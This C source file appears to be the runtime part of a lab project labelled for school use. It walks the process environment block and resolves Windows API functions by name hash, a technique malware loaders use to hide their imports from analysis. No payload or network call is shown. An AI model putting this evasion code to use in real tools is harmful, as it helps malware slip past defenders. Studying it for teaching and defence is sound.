/*
 * runtime.c - PEB-walk module/function resolution, selected byte hash,
 * string decode helper, delay and debug output.
 * Generated project; authorized school lab use ONLY.
 */
#include <windows.h>
#include "runtime.h"
#include "config.h"
#include "hashes.h"
#include "strings.h"

/* ------------------------------------------------------------------ */
/* selected byte hash - must stay identical to hashes.py / HASH_C_SNIPPET */
/* 0 = djb2, 1 = ror13, 2 = crc32 (IEEE reflected), 3 = fnv1a          */
/* ------------------------------------------------------------------ */
#if HASH_ALGO == 0
static unsigned long wf_hash(const unsigned char* d, unsigned n) {
    unsigned long h = 5381UL;
    while (n--) { h = h * 33UL + (unsigned long)*d++; }
    return h & 0xFFFFFFFFUL;
}
#elif HASH_ALGO == 1
static unsigned long wf_hash(const unsigned char* d, unsigned n) {
    unsigned long h = 0UL;
    while (n--) {
        h = (h >> 13) | (h << 19);              /* rotr32(h, 13) */
        h += (unsigned long)*d++;
    }
    return h & 0xFFFFFFFFUL;
}
#elif HASH_ALGO == 2
static unsigned long wf_hash(const unsigned char* d, unsigned n) {
    unsigned long h = 0xFFFFFFFFUL;
    unsigned i;
    while (n--) {
        h ^= (unsigned long)*d++;
        for (i = 0; i < 8; i++) {
            h = (h >> 1) ^ (0xEDB88320UL & (0UL - (h & 1UL)));
        }
    }
    return (h ^ 0xFFFFFFFFUL) & 0xFFFFFFFFUL;
}
#else
static unsigned long wf_hash(const unsigned char* d, unsigned n) {
    unsigned long h = 0x811C9DC5UL;
    while (n--) { h ^= (unsigned long)*d++; h *= 0x01000193UL; }
    return h & 0xFFFFFFFFUL;
}
#endif

/* hash of the UTF-16LE encoding of the uppercased wide string */
static unsigned long wf_hash_upper_utf16(const unsigned short* s, unsigned chars) {
    unsigned char buf[2 * 130];
    unsigned i;
    if (chars > 130) chars = 130;
    for (i = 0; i < chars; i++) {
        unsigned short c = s[i];
        if (c >= (unsigned short)'a' && c <= (unsigned short)'z') {
            c = (unsigned short)(c - (unsigned short)32);
        }
        buf[2 * i]     = (unsigned char)(c & 0xFFu);
        buf[2 * i + 1] = (unsigned char)((c >> 8) & 0xFFu);
    }
    return wf_hash(buf, chars * 2);
}

static unsigned wf_len(const char* s) {
    unsigned n = 0;
    while (s[n]) n++;
    return n;
}

/* ------------------------------------------------------------------ */
/* PEB module walk (InMemoryOrderModuleList, hashed BaseDllName)       */
/* ------------------------------------------------------------------ */
#if DEBUG_OUT
/* diagnostic: fill info about the idx-th module in the walk order.
   returns 1 if it exists, 0 if the list ended first. */
int wf_dbg_module(unsigned idx, char* nameout, unsigned namecap,
                  unsigned long* hashout, void** baseout) {
    void* peb;
    void* ldr;
    LIST_ENTRY* head;
    LIST_ENTRY* e;
    unsigned i = 0;
#if ARCH_X64
    __asm__ volatile ("mov %0, qword ptr gs:[0x60]" : "=r"(peb) :: "memory");
#else
    __asm__ volatile ("mov %0, dword ptr fs:[0x30]" : "=r"(peb) :: "memory");
#endif
    if (peb == NULL) return 0;
    ldr = *(void**)((char*)peb + 0x18);
    if (ldr == NULL) return 0;
#if ARCH_X64
    head = (LIST_ENTRY*)((char*)ldr + 0x20);
#else
    head = (LIST_ENTRY*)((char*)ldr + 0x14);
#endif
    for (e = head->Flink; e != NULL && e != head; e = e->Flink, i++) {
        WF_UNICODE_STRING* bn;
        /* malformed/garbage entry: stop instead of faulting */
        if (((unsigned long)(unsigned long long)e) & 7) break;
        bn = (WF_UNICODE_STRING*)((char*)e + 0x48);
        /* unusable fields at ANY entry -> offsets are wrong on this build;
           stop instead of following e->Flink of possibly-garbage memory */
        if (bn->Buffer == NULL || bn->Length < 2 || bn->Length > 520) {
            if (i == idx) {
                nameout[0] = 0;
                *hashout = 0;
                if (baseout != NULL) *baseout = *(void**)((char*)e + 0x20);
                return 2;
            }
            return 0;
        }
        if (i == idx) {
            unsigned n, j;
            n = bn->Length / 2;
            if (n > namecap - 1) n = namecap - 1;
            for (j = 0; j < n; j++)
                nameout[j] = (char)(bn->Buffer[j] & 0xFF);
            nameout[n] = 0;
            *hashout = wf_hash_upper_utf16((const unsigned short*)bn->Buffer,
                                           bn->Length / 2);
            if (baseout != NULL) *baseout = *(void**)((char*)e + 0x20);
            return 1;
        }
    }
    return 0;
}
#endif

HMODULE wf_find_module(unsigned long name_hash) {
    void* peb;
    void* ldr;
    LIST_ENTRY* head;
    LIST_ENTRY* e;
#if ARCH_X64
    __asm__ volatile ("mov %0, qword ptr gs:[0x60]" : "=r"(peb) :: "memory");
#else
    __asm__ volatile ("mov %0, dword ptr fs:[0x30]" : "=r"(peb) :: "memory");
#endif
    if (peb == NULL) return NULL;
    ldr = *(void**)((char*)peb + 0x18);
    if (ldr == NULL) return NULL;
#if ARCH_X64
    head = (LIST_ENTRY*)((char*)ldr + 0x20);
#else
    head = (LIST_ENTRY*)((char*)ldr + 0x14);
#endif
    for (e = head->Flink; e != NULL && e != head; e = e->Flink) {
        WF_UNICODE_STRING* bn;
        void* dllbase;
#if ARCH_X64
        bn      = (WF_UNICODE_STRING*)((char*)e + 0x48);  /* BaseDllName */
        dllbase = *(void**)((char*)e + 0x20);             /* DllBase     */
#else
        bn      = (WF_UNICODE_STRING*)((char*)e + 0x24);
        dllbase = *(void**)((char*)e + 0x10);
#endif
        if (bn->Buffer == NULL || bn->Length < 2) continue;
        if (wf_hash_upper_utf16((const unsigned short*)bn->Buffer, bn->Length / 2) == name_hash) {
            return (HMODULE)dllbase;
        }
    }
    return NULL;
}

/* ------------------------------------------------------------------ */
/* export directory walk by name hash                                  */
/* ------------------------------------------------------------------ */
/* hash of the UTF-16LE uppercased ASCII name, with ".DLL" appended when
   missing (forwarder strings use "KERNELBASE.Function" form) */
static unsigned long wf_modhash_ascii(const char* s, unsigned n) {
    unsigned short wide[66];
    unsigned i, j = 0;
    int has_ext = 0;
    if (n > 60) n = 60;
    for (i = 0; i < n; i++) {
        unsigned short c = (unsigned char)s[i];
        if (c >= (unsigned short)'a' && c <= (unsigned short)'z')
            c = (unsigned short)(c - 32);
        if (c == (unsigned short)'.') has_ext = 1;
        wide[j++] = c;
    }
    if (!has_ext) {
        wide[j++] = '.'; wide[j++] = 'D'; wide[j++] = 'L'; wide[j++] = 'L';
    }
    return wf_hash_upper_utf16(wide, j);
}

void* wf_find_func_deep(HMODULE mod, unsigned long func_hash, int depth);

void* wf_find_func_deep(HMODULE mod, unsigned long func_hash, int depth) {
    unsigned char* base = (unsigned char*)mod;
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS* nt;
    IMAGE_EXPORT_DIRECTORY* exp;
    const DWORD* names;
    const WORD* ords;
    const DWORD* funcs;
    const IMAGE_DATA_DIRECTORY* dir;
    DWORD dir_start, dir_end;
    DWORD i;
    if (base == NULL || depth > 3) return NULL;
    dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;
    dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dir->VirtualAddress == 0) return NULL;
    exp = (IMAGE_EXPORT_DIRECTORY*)(base + dir->VirtualAddress);
    dir_start = dir->VirtualAddress;
    dir_end = dir_start + dir->Size;
    names = (const DWORD*)(base + exp->AddressOfNames);
    ords  = (const WORD*)(base + exp->AddressOfNameOrdinals);
    funcs = (const DWORD*)(base + exp->AddressOfFunctions);
    for (i = 0; i < exp->NumberOfNames; i++) {
        const char* nm = (const char*)(base + names[i]);
        if (wf_hash((const unsigned char*)nm, wf_len(nm)) == func_hash) {
            unsigned char* p = base + funcs[ords[i]];
            DWORD rva = funcs[ords[i]];
            if (rva >= dir_start && rva < dir_end) {
                /* forwarded export: p points at "MODULE.Function" ASCII */
                char buf[80];
                const char* dot;
                unsigned k = 0;
                HMODULE fwd_mod;
                if (depth >= 3) return NULL;
                while (p[k] && k < sizeof(buf) - 1) { buf[k] = p[k]; k++; }
                buf[k] = 0;
                dot = buf;
                while (*dot && *dot != '.') dot++;
                if (*dot != '.') return NULL;
                fwd_mod = wf_find_module(
                    wf_modhash_ascii(buf, (unsigned)(dot - buf)));
                if (fwd_mod == NULL) return NULL;
                /* hash the ASCII function part after the dot */
                return wf_find_func_deep(fwd_mod,
                    wf_hash((const unsigned char*)(dot + 1),
                            wf_len(dot + 1)), depth + 1);
            }
            return p;
        }
    }
    return NULL;
}

void* wf_find_func(HMODULE mod, unsigned long func_hash) {
    return wf_find_func_deep(mod, func_hash, 0);
}

void* wf_kfunc(unsigned long func_hash) {
    HMODULE k32 = wf_find_module(HASH_M_KERNEL32_DLL);
    return wf_find_func(k32, func_hash);
}

/* ------------------------------------------------------------------ */
DWORD wf_delay_ms(DWORD ms) {
    typedef HANDLE (WINAPI* fn_gcp_t)(void);
    typedef DWORD (WINAPI* fn_wfso_t)(HANDLE, DWORD);
    HMODULE k32 = wf_find_module(HASH_M_KERNEL32_DLL);
    fn_gcp_t gcp;
    fn_wfso_t wfso;
    if (k32 == NULL) return 0;
    gcp  = (fn_gcp_t)wf_find_func(k32, HASH_GETCURRENTPROCESS);
    wfso = (fn_wfso_t)wf_find_func(k32, HASH_WAITFORSINGLEOBJECT);
    if (gcp == NULL || wfso == NULL) return 0;
    return wfso(gcp(), ms);   /* process handle is never signalled -> plain delay */
}

void wf_dbg(const char* s) {
#if DEBUG_OUT
    typedef void (WINAPI* fn_odsa_t)(const char*);
    HMODULE k32 = wf_find_module(HASH_M_KERNEL32_DLL);
    fn_odsa_t f;
    if (k32 == NULL || s == NULL) return;
    f = (fn_odsa_t)wf_find_func(k32, HASH_OUTPUTDEBUGSTRINGA);
    if (f != NULL) f(s);
#else
    (void)s;
#endif
}

void wf_copy(void* dst, const void* src, unsigned long n) {
    unsigned char* d = (unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    while (n--) { *d++ = *s++; }
}

void wf_zero(void* dst, unsigned long n) {
    unsigned char* d = (unsigned char*)dst;
    while (n--) { *d++ = 0; }
}
